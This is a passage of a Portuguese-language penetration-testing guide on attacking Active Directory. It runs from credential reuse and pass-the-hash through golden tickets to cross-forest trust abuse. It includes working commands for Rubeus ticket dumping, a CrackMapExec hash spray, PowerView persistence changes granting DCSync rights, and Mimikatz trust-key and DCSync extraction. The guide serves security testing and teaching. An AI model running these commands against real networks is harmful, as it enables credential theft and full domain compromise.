Depois de obter algumas credenciais, você pode verificar se tem acesso a alguma **máquina**. Para isso, você pode usar o **CrackMapExec** para tentar se conectar a vários servidores com diferentes protocolos, de acordo com as varreduras de portas.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Elevação local de privilégios

Se você comprometeu credenciais ou uma sessão como usuário comum do domínio e consegue acessar **qualquer máquina do domínio**, procure um caminho para **escalar privilégios localmente e coletar credenciais**. Privilégios de administrador local podem permitir que você **extraia hashes de outros usuários** da memória (LSASS) e do armazenamento local (SAM).

Este livro tem uma página completa sobre [**escalada local de privilégios no Windows**](../windows-local-privilege-escalation/index.html) e uma [**lista de verificação**](../checklist-windows-privilege-escalation.md). Além disso, não se esqueça de usar o [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tickets da sessão atual

É muito **improvável** que você encontre **tickets** do usuário atual que **concedam permissão para acessar** recursos inesperados, mas você pode verificar:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Relay NTLM

Com credenciais de domínio ou uma sessão de usuário, volte a examinar os [**ataques de retransmissão**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM: técnicas de enumeração autenticada e coerção podem revelar caminhos de retransmissão indisponíveis durante o reconhecimento não autenticado.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Procure credenciais em compartilhamentos de computador | Compartilhamentos SMB

Agora que você tem algumas credenciais básicas, deve verificar se consegue **encontrar** **arquivos interessantes compartilhados no AD**. Você pode fazer isso manualmente, mas é uma tarefa muito entediante e repetitiva (ainda mais se encontrar centenas de documentos para verificar).

[**Acesse este link para conhecer as ferramentas que você pode usar.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Roubar credenciais NTLM

Se você consegue **acessar outros PCs ou compartilhamentos** , pode **colocar arquivos** (como um arquivo SCF) que, se forem acessados de alguma forma, vão **acionar uma autenticação NTLM contra você** , permitindo que você **roube** o **desafio NTLM** para quebrá-lo:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Pesadelo da impressão

Essa vulnerabilidade permitia que qualquer usuário autenticado **comprometesse o controlador de domínio**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Escalonamento de privilégios no Active Directory COM credenciais/sessão privilegiadas

**Para as técnicas a seguir, uma conta de usuário de domínio comum não é suficiente: você precisa de privilégios/credenciais especiais para realizar esses ataques.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Extração de hashes

Esperamos que você tenha conseguido **comprometer alguma conta de administrador local** usando [AsRepRoast](asreproast.md), [spray de senhas](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), inclusive por meio de retransmissão, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [escalar privilégios localmente](../windows-local-privilege-escalation/index.html).\
Então, é hora de despejar todos os hashes da memória e do sistema local.\
[**Leia esta página sobre diferentes maneiras de obter os hashes.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Passar o hash

**Depois de obter o hash de um usuário**, você pode usá-lo para **se passar por ele** .\
Você precisa usar uma **ferramenta** que **realize** a **autenticação NTLM usando** esse **hash**; **ou** pode criar um novo **logon de sessão** e **injetar** esse **hash** no **LSASS**, assim, sempre que uma **autenticação NTLM for realizada**, esse **hash será usado.** É isso que a última opção faz no Mimikatz.\
[**Leia esta página para obter mais informações.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass the Hash/Pass the Key

Este ataque tem como objetivo **usar o hash NTLM do usuário para solicitar tíquetes Kerberos**, como alternativa ao método comum de Pass The Hash pelo protocolo NTLM. Portanto, pode ser especialmente **útil em redes nas quais o protocolo NTLM está desativado** e somente **o Kerberos é permitido** como protocolo de autenticação.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Passar o tíquete

No método de ataque **Pass The Ticket (PTT)** , os invasores **roubam o tíquete de autenticação de um usuário** , em vez de sua senha ou de seus hashes. Esse tíquete roubado é então usado para **se passar pelo usuário**, obtendo acesso não autorizado a recursos e serviços da rede.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Reutilização de credenciais

Se você tiver o **hash** ou a **senha** de um **administrado**r local, tente **fazer logon localmente** em outros **PCs** com ele.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Observe que isso gera bastante **ruído** , e o **LAPS** poderia **mitigar** esse problema.

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Abuso do MSSQL e vínculos confiáveis

Se um usuário tiver privilégios para **acessar instâncias do MSSQL**, ele poderá usá-las para **executar comandos** no host MSSQL (se estiverem sendo executadas como SA), **roubar** o **hash** NetNTLM ou até mesmo realizar um **ataque** de **retransmissão**.\
Se uma instância do MSSQL for considerada confiável por outra instância por meio de um vínculo de banco de dados, um usuário com privilégios sobre o banco de dados vinculado poderá **usar a relação de confiança para executar consultas na outra instância**. Essas relações de confiança podem ser encadeadas e, eventualmente, chegar a um banco de dados mal configurado no qual o usuário pode executar comandos.\
**As conexões entre bancos de dados funcionam até mesmo entre relações de confiança de florestas.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Abuso de plataformas de gerenciamento de ativos de TI e implantação

Pacotes de inventário e implantação de terceiros frequentemente expõem caminhos privilegiados para obter credenciais e executar código. Consulte:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegação irrestrita

Se você encontrar qualquer objeto Computer com o atributo [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) e tiver privilégios de domínio no computador, poderá extrair da memória os TGTs de todos os usuários que fizerem login no computador.\
Assim, se um **Administrador do Domínio fizer login no computador**, você poderá extrair o TGT dele e se passar por ele usando [Pass the Ticket](pass-the-ticket.md).\
Graças à delegação restrita, você pode até mesmo **comprometer automaticamente um servidor de impressão** (esperamos que seja um DC).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Delegação restrita

Se um usuário ou computador tiver permissão para usar a "Delegação restrita", poderá **se passar por qualquer usuário para acessar determinados serviços em um computador**.\
Então, se você **comprometer o hash** desse usuário/computador, poderá **se passar por qualquer usuário** (até mesmo administradores de domínio) para acessar determinados serviços.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Delegação restrita baseada em recursos

Ter privilégios de **ESCRITA** em um objeto do Active Directory de um computador remoto permite obter execução de código com **privilégios elevados**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Abuso de permissões/ACLs

O usuário comprometido pode ter **privilégios interessantes sobre alguns objetos do domínio** que podem permitir que você **se movimente** lateralmente e **eleve** seus privilégios.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Abuso do serviço Spooler de Impressão

A descoberta de um **serviço Spooler em escuta** no domínio pode ser **explorada** para **obter novas credenciais** e **elevar privilégios**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Abuso de sessões de terceiros

Se **outros usuários** **acessarem** a máquina **comprometida** , é possível **obter credenciais da memória** e até mesmo **injetar beacons nos processos deles** para se passar por eles.\
Normalmente, os usuários acessam o sistema via RDP. Veja aqui como realizar alguns ataques contra sessões RDP de terceiros:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

O **LAPS** fornece um sistema para gerenciar a **senha do Administrador local** em computadores associados ao domínio, garantindo que ela seja **aleatória**, exclusiva e **alterada** com frequência. Essas senhas são armazenadas no Active Directory, e o acesso é controlado por ACLs, sendo permitido apenas a usuários autorizados. Com permissões suficientes para acessar essas senhas, é possível avançar para outros computadores.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Roubo de certificados

Para obter uma visão geral do registro no AD CS, do mapeamento de certificados e da enumeração antes de tentar roubar certificados ou abusar de modelos, consulte a [visão geral dos certificados do AD](ad-certificates.md).

**Coletar certificados** da máquina comprometida pode ser uma forma de escalar privilégios no ambiente:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Abuso de modelos de certificado

Se houver **modelos vulneráveis** configurados, é possível abusar deles para escalar privilégios:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Pós-exploração com uma conta de alto privilégio

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Extração de credenciais do domínio

Depois de obter privilégios de **Administrador do Domínio** ou, melhor ainda, de **Administrador da Empresa** , você pode **extrair** o **banco de dados do domínio**: _ntds.dit_.

[**Mais informações sobre o ataque DCSync podem ser encontradas aqui**](dcsync.md).

[**Mais informações sobre como roubar o NTDS.dit podem ser encontradas aqui**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Um arquivo de backup legível que contenha `ntds.dit` junto com o hive `SYSTEM` deve ser tratado como material de diretório exposto mesmo antes da extração. Um hash de senha antigo não torna seguros os outros atributos do objeto: campos como `description` podem conter credenciais ou notas operacionais. Inspecione primeiro os nomes dos membros do arquivo e mantenha o conteúdo extraído do banco de dados fora da saída de enumeração rotineira.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Escalonamento de privilégios como persistência

Algumas das técnicas discutidas anteriormente podem ser usadas para persistência.\
Por exemplo, você poderia:

- Tornar usuários vulneráveis ao [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Tornar usuários vulneráveis ao [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Conceder privilégios de [**DCSync**](#dcsync) a um usuário

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Ticket Prateado

O **ataque Silver Ticket** cria um **ticket legítimo de concessão de serviço (TGS)** para um serviço específico usando o **hash NTLM** (por exemplo, o **hash da conta do PC**). Esse método é usado para **acessar os privilégios do serviço**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Ticket Dourado

Um **ataque Golden Ticket** envolve um invasor obtendo acesso ao **hash NTLM da conta krbtgt** em um ambiente do Active Directory (AD). Essa conta é especial porque é usada para assinar todos os **tickets de concessão de tíquete (TGTs)**, essenciais para a autenticação na rede do AD.

Assim que o atacante obtém esse hash, ele pode criar **TGTs** para qualquer conta que escolher (ataque de ticket prateado).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Ticket de diamante

São como tickets dourados forjados de modo a **contornar os mecanismos comuns de detecção de tickets dourados.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Persistência de conta por certificados**

**Ter certificados de uma conta ou poder solicitá-los** é uma ótima maneira de manter a persistência na conta do usuário (mesmo que ele altere a senha):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Persistência no domínio por certificados**

**Também é possível usar certificados para manter a persistência com privilégios elevados no domínio:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Grupo AdminSDHolder

O objeto **AdminSDHolder** no Active Directory garante a segurança de **grupos privilegiados** (como Domain Admins e Enterprise Admins), aplicando uma **Lista de Controle de Acesso (ACL)** padrão a esses grupos para impedir alterações não autorizadas. No entanto, esse recurso pode ser explorado: se um atacante modificar a ACL do AdminSDHolder para conceder acesso total a um usuário comum, esse usuário obterá amplo controle sobre todos os grupos privilegiados. Assim, essa medida de segurança, criada para proteger, pode acabar tendo o efeito contrário, permitindo acesso indevido se não for monitorada de perto.

[**Mais informações sobre o grupo AdminDSHolder aqui.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Credenciais DSRM

Em cada **Controlador de Domínio (DC)**, existe uma conta de **administrador local** . Ao obter direitos de administrador nessa máquina, é possível extrair o hash do Administrador local usando **mimikatz**. Depois disso, é necessário modificar o registro para **habilitar o uso dessa senha**, permitindo o acesso remoto à conta do Administrador local.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Persistência por ACL

Você pode **conceder** algumas **permissões especiais** a um **usuário** sobre determinados objetos do domínio, permitindo que ele **eleve seus privilégios no futuro**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Descritores de segurança

Os **descritores de segurança** são usados para **armazenar** as **permissões** que um **objeto** tem **sobre** outro **objeto**. Se você puder simplesmente **fazer** uma **pequena alteração** no **descritor de segurança** de um objeto, poderá obter privilégios bastante interessantes sobre esse objeto sem precisar ser membro de um grupo privilegiado.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Objetos dinâmicos para antiforense/evasão

Abuse a classe auxiliar `dynamicObject` para criar principais/GPOs/registros DNS de curta duração com `entryTTL`/`msDS-Entry-Time-To-Die`; eles se autodestroem sem deixar tombstones, apagando evidências LDAP enquanto deixam SIDs órfãos, referências `gPLink` quebradas ou respostas DNS em cache (por exemplo, poluição de ACEs do AdminSDHolder ou redirecionamentos maliciosos de `gPCFileSysPath`/DNS integrado ao AD).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Chave Mestra

Altere o **LSASS** na memória para estabelecer uma **senha universal**, concedendo acesso a todas as contas do domínio.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP personalizado

[Saiba aqui o que é um SSP (Provedor de Suporte de Segurança).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Você pode criar seu **próprio SSP** para **capturar** em **texto não criptografado** as **credenciais** usadas para acessar a máquina.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Ele registra um **novo Controlador de Domínio** no AD e o usa para **enviar atributos** (SIDHistory, SPNs...) a objetos especificados **sem** deixar **logs** sobre as **modificações**. Você **precisa de privilégios de DA** e deve estar dentro do **domínio raiz**.\
Observe que, se você usar dados incorretos, aparecerão logs bem desagradáveis.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Persistência com LAPS

Anteriormente, discutimos como escalar privilégios caso você tenha **permissões suficientes para ler as senhas do LAPS**. No entanto, essas senhas também podem ser usadas para **manter a persistência**.\
Confira:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Escalonamento de privilégios na floresta - relações de confiança entre domínios

A Microsoft considera a **Floresta** como o limite de segurança. Isso significa que **o comprometimento de um único domínio pode potencialmente levar ao comprometimento de toda a Floresta**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

Uma [**relação de confiança entre domínios**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) é um mecanismo de segurança que permite que um usuário de um **domínio** acesse recursos em outro **domínio**. Essencialmente, ela cria uma ligação entre os sistemas de autenticação dos dois domínios, permitindo que as verificações de autenticação ocorram sem interrupções. Quando os domínios configuram uma relação de confiança, eles trocam e mantêm **chaves** específicas em seus **Controladores de Domínio (DCs)**, que são essenciais para a integridade da relação de confiança.

Em um cenário típico, se um usuário pretende acessar um serviço em um **domínio confiável**, primeiro deve solicitar um tíquete especial, conhecido como **TGT entre domínios** , ao DC do próprio domínio. Esse TGT é criptografado com uma **chave** compartilhada, acordada por ambos os domínios. Em seguida, o usuário apresenta esse TGT ao **DC do domínio confiável** para obter um tíquete de serviço (**TGS**). Após a validação bem-sucedida do TGT entre domínios pelo DC do domínio confiável, ele emite um TGS, concedendo ao usuário acesso ao serviço.

**Etapas**:

1. Um **computador cliente** no **Domínio 1** inicia o processo usando seu **hash NTLM** para solicitar um **tíquete de concessão de tíquete (TGT)** ao seu **Controlador de Domínio (DC1)**.
2. O DC1 emite um novo TGT se o cliente for autenticado com sucesso.
3. O cliente solicita então um **TGT entre domínios** ao DC1, necessário para acessar recursos no **Domínio 2**.
4. O TGT entre domínios é criptografado com uma **chave de confiança** compartilhada entre o DC1 e o DC2 como parte da relação de confiança bidirecional entre os domínios.
5. O cliente leva o TGT entre domínios ao **Controlador de Domínio do Domínio 2 (DC2)**.
6. O DC2 verifica o TGT entre domínios usando a chave de confiança compartilhada e, se for válido, emite um **Ticket-Granting Service (TGS)** para o servidor do Domínio 2 ao qual o cliente deseja acessar.
7. Por fim, o cliente apresenta esse TGS ao servidor, criptografado com o hash da conta do servidor, para obter acesso ao serviço no Domínio 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Diferentes relações de confiança

É importante observar que **uma relação de confiança pode ser unidirecional ou bidirecional**. Nas opções bidirecionais, ambos os domínios confiam um no outro, mas, na relação de confiança **unidirecional** , um dos domínios será o **confiado** e o outro, o domínio **confiador** . Neste último caso, **só será possível acessar recursos no domínio confiador a partir do domínio confiado**.

Se o Domínio A confia no Domínio B, A é o domínio confiador e B, o domínio confiado. Além disso, no **Domínio A**, essa será uma relação de confiança **de saída**; e, no **Domínio B**, será uma relação de confiança **de entrada**.

**Diferentes relações de confiança**

- **Relações de confiança pai-filho**: Esta é uma configuração comum dentro da mesma floresta, na qual um domínio filho tem automaticamente uma relação de confiança transitiva bidirecional com o domínio pai. Essencialmente, isso significa que as solicitações de autenticação podem fluir sem problemas entre o domínio pai e o filho.
- **Relações de confiança de atalho**: Conhecidas como "relações de confiança de atalho", elas são estabelecidas entre domínios filhos para acelerar os processos de encaminhamento. Em florestas complexas, os encaminhamentos de autenticação normalmente precisam subir até a raiz da floresta e, em seguida, descer até o domínio de destino. A criação de atalhos encurta esse percurso, o que é especialmente benéfico em ambientes geograficamente dispersos.
- **Relações de confiança externas**: São configuradas entre domínios diferentes e sem relação entre si e, por natureza, não são transitivas. De acordo com a [documentação da Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), as relações de confiança externas são úteis para acessar recursos em um domínio fora da floresta atual que não está conectado por uma relação de confiança entre florestas. A filtragem de SID reforça a segurança das relações de confiança externas.
- **Relações de confiança de raiz de árvore**: Essas relações de confiança são estabelecidas automaticamente entre o domínio raiz da floresta e uma nova raiz de árvore adicionada. Embora não sejam comuns, as relações de confiança de raiz de árvore são importantes para adicionar novas árvores de domínio a uma floresta, permitindo que mantenham um nome de domínio exclusivo e garantindo a transitividade bidirecional. Mais informações podem ser encontradas no [guia da Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Relações de confiança entre florestas**: Esse tipo de relação é uma relação de confiança transitiva bidirecional entre os domínios raiz de duas florestas, que também aplica a filtragem de SID para reforçar as medidas de segurança.
- **Relações de confiança MIT**: Essas relações são estabelecidas com domínios Kerberos não Windows em conformidade com a [RFC4120](https://tools.ietf.org/html/rfc4120). As relações de confiança MIT são um pouco mais especializadas e atendem a ambientes que exigem integração com sistemas baseados em Kerberos fora do ecossistema Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Outras diferenças nas **relações de confiança**

- Uma relação de confiança também pode ser **transitiva** (A confia em B, B confia em C, então A confia em C) ou **não transitiva**.
- Uma relação de confiança pode ser configurada como **confiança bidirecional** (ambos confiam um no outro) ou como **confiança unidirecional** (apenas um deles confia no outro).

### <span class="translation-source-anchor" id="attack-path"></span>Caminho de ataque

1. **Enumere** as relações de confiança
2. Verifique se algum **principal de segurança** (usuário/grupo/computador) tem **acesso** aos recursos do **outro domínio**, talvez por meio de entradas ACE ou por pertencer a grupos do outro domínio. Procure **relações entre domínios** (provavelmente foi por isso que a relação de confiança foi criada).
   1. Neste caso, kerberoast pode ser outra opção.
3. **Comprometa** as **contas** que podem **se mover lateralmente** entre domínios.

Atacantes com acesso a recursos em outro domínio podem fazê-lo por meio de três mecanismos principais:

- **Associação a grupos locais**: Principais de segurança podem ser adicionados a grupos locais em máquinas, como o grupo “Administradores” em um servidor, concedendo-lhes controle significativo sobre essa máquina.
- **Associação a grupos de domínios externos**: Principais de segurança também podem ser membros de grupos dentro do domínio externo. No entanto, a eficácia desse método depende da natureza da relação de confiança e do escopo do grupo.
- **Listas de controle de acesso (ACLs)**: Principais de segurança podem ser especificados em uma **ACL**, especialmente como entidades em **ACEs** dentro de uma **DACL**, concedendo-lhes acesso a recursos específicos. Para quem deseja se aprofundar na mecânica de ACLs, DACLs e ACEs, o white paper intitulado “[Um ACE na manga](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” é um recurso inestimável.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Encontre usuários/grupos externos com permissões

Você pode verificar **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** para encontrar principais de segurança estrangeiros no domínio. Eles serão usuários/grupos de **um domínio/floresta externo**.

Você pode verificar isso no **BloodHound** ou usando o PowerView:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Escalonamento de privilégios de filho para pai na floresta

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Outras maneiras de enumerar relações de confiança entre domínios:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Há **2 chaves de confiança**, uma para _Filho --> Pai_ e outra para _Pai_ --> _Filho_.\
> Você pode obter aquela usada pelo domínio atual com:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Injeção de SID-History

Escale privilégios para administrador da empresa no domínio filho/pai explorando a relação de confiança com a injeção de SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Explorar NC de configuração gravável

É crucial entender como o Contexto de Nomeação de Configuração (NC) pode ser explorado. O NC de Configuração serve como repositório central de dados de configuração em toda uma floresta em ambientes do Active Directory (AD). Esses dados são replicados para cada Controlador de Domínio (DC) da floresta, e os DCs graváveis mantêm uma cópia gravável da NC de Configuração. Para explorar isso, é necessário ter **privilégios SYSTEM em um DC**, de preferência em um DC filho.

**Vincular GPO ao site do DC raiz**

O contêiner Sites da NC de Configuração inclui informações sobre os sites de todos os computadores associados ao domínio na floresta do AD. Com privilégios SYSTEM em qualquer DC, os invasores podem vincular GPOs aos sites do DC raiz. Essa ação pode comprometer o domínio raiz, manipulando as políticas aplicadas a esses sites.

Para informações aprofundadas, pode-se consultar pesquisas sobre [como contornar a filtragem de SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Para um fluxo de trabalho prático de vinculação de sites a partir de um DC filho, consulte [vinculação de GPOs de sites entre domínios](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Comprometer qualquer gMSA na floresta**

Um vetor de ataque consiste em visar gMSAs privilegiadas no domínio. A chave raiz do KDS, essencial para calcular as senhas das gMSAs, é armazenada na NC de Configuração. Com privilégios SYSTEM em qualquer DC, é possível acessar a chave raiz do KDS e calcular as senhas de qualquer gMSA da floresta.

Uma análise detalhada e orientações passo a passo estão disponíveis em:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Ataque complementar a MSA delegada (BadSuccessor – abuso de atributos de migração):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Pesquisa externa adicional: [Ataques de confiança Golden gMSA](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Ataque de alteração do esquema**

Esse método exige paciência, pois é preciso esperar a criação de novos objetos privilegiados do AD. Com privilégios SYSTEM, um invasor pode modificar o esquema do AD para conceder a qualquer usuário controle total sobre todas as classes. Isso pode levar ao acesso não autorizado e ao controle de objetos do AD recém-criados.

Saiba mais em [Ataques de confiança por alteração do esquema](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**De DA a EA com ADCS ESC5**

A vulnerabilidade ADCS ESC5 explora o controle sobre objetos da Infraestrutura de Chave Pública (PKI) para criar um modelo de certificado que permite a autenticação como qualquer usuário da floresta. Como os objetos PKI ficam na NC de Configuração, comprometer um DC filho gravável permite executar ataques ESC5.

Leia mais sobre isso em [De DA a EA com ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> Em cenários sem ADCS, o invasor pode configurar os componentes necessários, conforme discutido em [Como escalar de administradores de domínio filho a administradores corporativos](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Domínio de floresta externa — unidirecional (de entrada) ou bidirecional

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

Nesse cenário, **um domínio externo confia no seu domínio** , concedendo a você **permissões indeterminadas** sobre ele. Será necessário descobrir **quais entidades de segurança do seu domínio têm acesso ao domínio externo e qual é esse acesso** e, em seguida, tentar explorá-lo:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Domínio de floresta externa — unidirecional (de saída)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

Nesse cenário, **seu domínio** está **confiando** alguns **privilégios** a uma entidade de segurança de **outros domínios**.

No entanto, quando um **domínio é considerado confiável** pelo domínio que confia nele, o domínio confiável **cria um usuário** com um **nome previsível** e usa como **senha a senha de confiança**. Isso significa que é possível **acessar um usuário do domínio que confia para entrar no domínio confiável** , enumerá-lo e tentar escalar ainda mais os privilégios:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Outra maneira de comprometer o domínio confiável é encontrar um [**link confiável do SQL**](abusing-ad-mssql.md#mssql-trusted-links) criado na **direção oposta** à relação de confiança entre os domínios (o que não é muito comum).

Outra forma de comprometer o domínio confiável é aguardar em uma máquina na qual um **usuário do domínio confiável possa acessar** para fazer login via **RDP**. Em seguida, o invasor poderia injetar código no processo da sessão RDP e, a partir daí, **acessar o domínio de origem da vítima** .\
